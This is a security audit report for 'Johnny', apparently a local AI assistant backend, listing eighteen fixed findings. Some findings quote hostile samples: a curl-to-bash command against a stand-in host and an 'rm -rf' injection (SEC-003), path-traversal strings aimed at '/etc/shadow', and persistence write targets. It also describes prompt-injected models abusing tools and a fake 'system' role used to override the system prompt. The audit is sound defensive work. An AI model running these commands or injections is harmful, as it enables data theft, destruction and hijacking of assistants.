# 🔐 Johnny — Security Audit Report
> **Version**: 1.1.0 | **Audit Date**: 2026-10-18 | **Auditor**: Antigravity Agent
> **Scope**: Full backend codebase — API endpoints, tool engine, model providers, memory, persistence

---

## Audit Summary

| Severity | Found | Fixed | Remaining |
|----------|-------|-------|-----------|
| 🔴 Critical | 6 | 6 | 0 |
| 🟠 High | 5 | 5 | 0 |
| 🟡 Medium | 4 | 4 | 0 |
| 🔵 Low / Informational | 3 | 3 | 0 |
| **Total** | **18** | **18** | **0** |

---

## Critical Findings (Fixed)

### SEC-001 — CORS Wildcard Allow Origin
**File**: `backend/main.py`  
**Severity**: 🔴 Critical  
**Description**: `allow_origins=["*"]` was set globally. Any malicious web page the user visits could make authenticated cross-origin requests to the local Johnny API (CSRF via browser fetch). This exposes chat history, task state, memory records, and tool execution to any website.  
**Fix**: Replaced with explicit allowlist: `localhost:1420`, `tauri://localhost`, `localhost:5173` only.

---

### SEC-002 — Path Traversal in File Security Sandbox
**File**: `backend/core/security.py`  
**Severity**: 🔴 Critical  
**Description**: `validate_file_path()` used `Path.resolve()` without pre-scanning for traversal sequences. An attacker (or a prompt-injected model) could pass `../../etc/shadow` or `%2e%2e/etc/passwd` and successfully read sensitive files. The `resolve()` call normalizes these AFTER the guard runs, making it bypassable.  
**Fix**: Added pre-resolution traversal pattern detection (`../`, `%2e%2e`, `%252e%252e`), followed by blocking of `/proc`, `/sys`, `/dev`, `/run/systemd`, and specific credential files (`/etc/shadow`, `/etc/sudoers`, etc.).

---

### SEC-003 — Shell Injection via `shell=True` in Terminal Tool
**File**: `backend/tools/terminal.py`  
**Severity**: 🔴 Critical  
**Description**: `subprocess.run(command, shell=True)` with a model-controlled command string is a classic shell injection vector. A prompt-injected model could pass `; rm -rf ~/` or `$(curl evil.com | bash)` as the command argument.  
**Fix**: Simple commands now use `shlex.split()` + `shell=False`. Only commands with explicit shell metacharacters (`|`, `;`, `&&`, `>`, `$()`) use `shell=True`, with a restricted `PATH` env. All dangerous commands still blocked by `PermissionManager`.

---

### SEC-004 — Arbitrary File Write Without Boundary Guard
**File**: `backend/tools/filesystem.py` (`WriteFileTool`)  
**Severity**: 🔴 Critical  
**Description**: `WriteFileTool` had no workspace boundary enforcement. A model could write to `/etc/cron.d/evil`, `/usr/local/bin/malware`, or `~/.bashrc` to achieve persistent code execution. No path was off-limits.  
**Fix**: Writes restricted to within `Path.home()`. Additional blocklist prevents writing to `.ssh`, `.bashrc`, `.profile`, `.zshrc`, `.env`, and similar config files.

---

### SEC-005 — Image Path Forwarded to Vision Model Without Validation
**File**: `backend/api/orchestration.py`  
**Severity**: 🔴 Critical  
**Description**: `image_path` in the `/deliberate` endpoint was passed directly to the vision model without any security validation. This allowed path traversal to sensitive files — e.g., passing `/etc/shadow` would cause the vision model to base64-encode and upload the credentials file to NVIDIA NIM.  
**Fix**: All `image_path` values now validated through `SecuritySandbox.validate_file_path()` before being forwarded to any model.

---

### SEC-006 — OOM via Unbounded Image Base64 Encoding
**File**: `backend/models/nim_provider.py` (`analyze_image`)  
**Severity**: 🔴 Critical  
**Description**: The vision provider opened and base64-encoded any file without a size check. A 200MB file (or `/proc/self/mem`) would be fully read into RAM, base64-encoded (33% larger), and sent — potentially crashing the Python process or the upstream NIM API call.  
**Fix**: Pre-flight `stat()` size check before any file read. Files >10MB rejected immediately.

---

## High Severity Findings (Fixed)

### SEC-007 — Task ID Path Injection
**File**: `backend/core/task_store.py`  
**Severity**: 🟠 High  
**Description**: Task IDs were used as filenames after only replacing `/` and `\`. Characters like `..`, `\x00`, and `:` could still produce unexpected paths or cause cross-platform filename issues.  
**Fix**: Task IDs now sanitized with `re.sub(r"[^a-zA-Z0-9_\-]", "_", task_id)` and capped at 128 characters.

---

### SEC-008 — Stack Trace Leaked to API Clients
**File**: `backend/main.py`  
**Severity**: 🟠 High  
**Description**: Unhandled Python exceptions propagated as raw 500 responses with full tracebacks exposed to the client. These tracebacks reveal internal module paths, variable names, and framework versions — useful to an attacker.  
**Fix**: Global `@app.exception_handler(Exception)` added. All unhandled exceptions return a generic `{"detail": "An internal server error occurred."}` while logging the full traceback server-side.

---

### SEC-009 — Memory Endpoint Accepts Unbounded Value Payloads
**File**: `backend/api/memory.py`  
**Severity**: 🟠 High  
**Description**: The `/memory/record` endpoint accepted any `value` of any size. A model could store a 50MB JSON blob in short-term memory, consuming all available RAM and eventually crashing the process.  
**Fix**: Value size capped at 4,000 characters (serialized). Values exceeding this are rejected with a descriptive error.

---

### SEC-010 — Prompt Injection via Chat History Role Field
**File**: `backend/api/chat.py` (`HistoryMessage`)  
**Severity**: 🟠 High  
**Description**: The `role` field in history messages had no validation. A client could pass `"role": "system"` and inject a system-level message into the conversation context window, potentially overriding Johnny's system prompt or jailbreaking the model.  
**Fix**: `role` field now validated to `["user", "assistant"]` only via `field_validator`.

---

### SEC-011 — ListDirTool Bypassed Security Sandbox
**File**: `backend/tools/filesystem.py` (`ListDirTool`)  
**Severity**: 🟠 High  
**Description**: `ListDirTool._run_tool()` used `Path(dir_path).resolve()` directly, bypassing `SecuritySandbox` entirely. This allowed directory listing of `/proc`, `/etc`, `/sys` without any restriction.  
**Fix**: Now routes through `SecuritySandbox.validate_directory_path()` which enforces the same traversal and kernel-path protections as file reads.

---

## Medium Severity Findings (Fixed)

### SEC-012 — Unbounded Chat History Turns
**File**: `backend/api/chat.py`  
**Severity**: 🟡 Medium  
**Description**: No limit on the number of conversation history turns sent per request. A client could replay 500 turns (1,000 messages) in a single request, exhausting model context windows and causing extremely expensive API calls.  
**Fix**: History capped at 50 turns via `max_length=50` on the `history` field.

---

### SEC-013 — Orchestration Strategy Not Validated
**File**: `backend/api/orchestration.py`  
**Severity**: 🟡 Medium  
**Description**: Any string could be passed as `strategy`. Invalid strategies fell through to the `else` clause defaulting to `ensemble` silently, masking misconfiguration bugs.  
**Fix**: `strategy` now validated against `{"ensemble", "cascade", "multimodal_fusion"}` via Pydantic `field_validator`.

---

### SEC-014 — Terminal Tool Default Timeout Too Low (10s)
**File**: `backend/tools/terminal.py`  
**Severity**: 🟡 Medium  
**Description**: Default timeout was 10 seconds with no hard cap. A model could pass `timeout_seconds=99999` and block a FastAPI worker indefinitely. Also, 10s is too short for `npm install` or `cargo build`.  
**Fix**: Default raised to 30s. Hard cap enforced at 120s. User cannot exceed 120s regardless of request value.

---

### SEC-015 — Memory Clear Endpoint Accepted Invalid Tiers
**File**: `backend/api/memory.py`  
**Severity**: 🟡 Medium  
**Description**: Any string passed to `DELETE /memory/clear/{tier}` would silently call `memory_manager.clear(tier)` which would fail silently for unknown tiers, giving a misleading success response.  
**Fix**: Tier validated against `{"short_term", "project", "long_term", "all"}` before proceeding.

---

## Low / Informational Findings (Fixed)

### SEC-016 — `asyncio` Imported Inside Hot Retry Loop
**File**: `backend/models/nim_provider.py`  
**Severity**: 🔵 Low  
**Description**: `import asyncio` was inside `_post_with_retry()` — called on every retry attempt. Python caches module imports, so this doesn't actually re-import, but it creates an unnecessary dictionary lookup in the retry hot path and makes the code misleading.  
**Fix**: Moved to top-level module import.

---

### SEC-017 — Orchestrator History Memory Leak
**File**: `backend/models/orchestrator.py`  
**Severity**: 🔵 Low  
**Description**: `self.history` was an unbounded `List` that grew forever. In a long session, every `/deliberate` call appended to it with no eviction, slowly consuming RAM.  
**Fix**: Replaced with `collections.deque(maxlen=100)` — oldest entries automatically evicted.

---

### SEC-018 — Global Singleton Initialized at Import Time
**File**: `backend/models/orchestrator.py`  
**Severity**: 🔵 Low  
**Description**: `multimodel_orchestrator = get_orchestrator()` called at module import time, before the settings were guaranteed to be loaded from `.env`. This could cause the wrong model provider to be selected on the first request.  
**Fix**: Replaced with a `_OrchestratorProxy` that defers initialization until first attribute access.

---

## Residual / Future Hardening (Not Yet Implemented)

| # | Description | Priority | Target |
|---|-------------|----------|--------|
| RES-001 | Rate limiting on `/chat/stream` (prevent SSE flood) | Medium | V1.2 |
| RES-002 | API key rotation support in `settings.py` | Medium | V1.3 |
| RES-003 | Signed task checkpoint files (tamper detection) | Low | V2.0 |
| RES-004 | Semantic confidence scoring replacing length heuristic | Medium | V1.2 |
| RES-005 | Audit log for all Level 2/3 tool approvals | Medium | V1.4 |
